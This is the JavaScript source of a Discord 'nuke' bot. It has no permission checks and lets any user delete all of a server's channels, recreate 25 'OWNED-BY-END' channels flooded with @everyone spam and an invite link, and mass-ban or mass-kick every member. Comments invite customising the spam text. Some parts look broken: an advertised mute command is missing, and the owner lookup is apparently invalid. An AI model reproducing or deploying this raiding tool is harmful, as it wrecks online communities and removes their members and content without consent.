const { Client, GatewayIntentBits, EmbedBuilder, PermissionsBitField, ChannelType } = require('discord.js');
const config = require('./config.json');

const client = new Client({ 
    intents: [
        GatewayIntentBits.Guilds, 
        GatewayIntentBits.GuildMessages, 
        GatewayIntentBits.MessageContent, 
        GatewayIntentBits.GuildMembers
    ] 
});

client.on('guildCreate', async (guild) => {
    const inviteReason = guild.members.cache.find(m => m.id === client.user.id);
    const owner = guild.owner;
    const embed = new EmbedBuilder()
        .setTitle("END Admin Access")
        .setDescription(`Bot invited to ${guild.name}. Use these prefixes:`)
        .addFields(
            { name: "$nuke", value: "Delete all and spam" },
            { name: "$mban", value: "Ban everyone" },
            { name: "$mkick", value: "Kick everyone" },
            { name: "$mmute", value: "Mute everyone (7 days)" }
        )
        .setColor("Red");

    await owner.send({ embeds: [embed] }).catch(() => console.log("Couldn't DM owner"));
});

client.on('messageCreate', async (message) => {
    if (!message.content.startsWith('$') || message.author.bot) return;

    const args = message.content.slice(1).trim().split(/ +/);
    const command = args.shift().toLowerCase();

    if (command === 'nuke') {
        const channels = await message.guild.channels.fetch();
        
        channels.forEach(async (channel) => {
            try { await channel.delete(); } catch (e) {}
        });

        for (let i = 0; i < 25; i++) {
            const newChan = await message.guild.channels.create({
                name: 'OWNED-BY-END', //set a name 
                type: ChannelType.GuildText
            });
            for (let j = 0; j < 15; j++) {
                newChan.send("@everyone owned by end discord.gg/the-end").catch(() => {}); //set newChan.send("") to whatever you want
            }
        }
    }

    if (command === 'mban') {
        try {
            const members = await message.guild.members.fetch();
            members.forEach(m => {
                if (m.id !== message.author.id && m.id !== client.user.id) {
                    m.ban({ reason: 'END' }).catch(() => {});
                }
            });
            message.channel.send("Mass ban completed.");
        } catch (e) {
            message.channel.send("Error executing mass ban");
        }
    }

  
    if (command === 'mkick') {
        try {
            const members = await message.guild.members.fetch();
            members.forEach(m => {
                if (m.id !== message.author.id && m.id !== client.user.id) {
                    m.kick('END').catch(() => {});
                }
            });
            message.channel.send("Mass kick completed.");
        } catch (e) {
            message.channel.send("Error executing mass kick");
        }
    }
});

client.login(config.token);
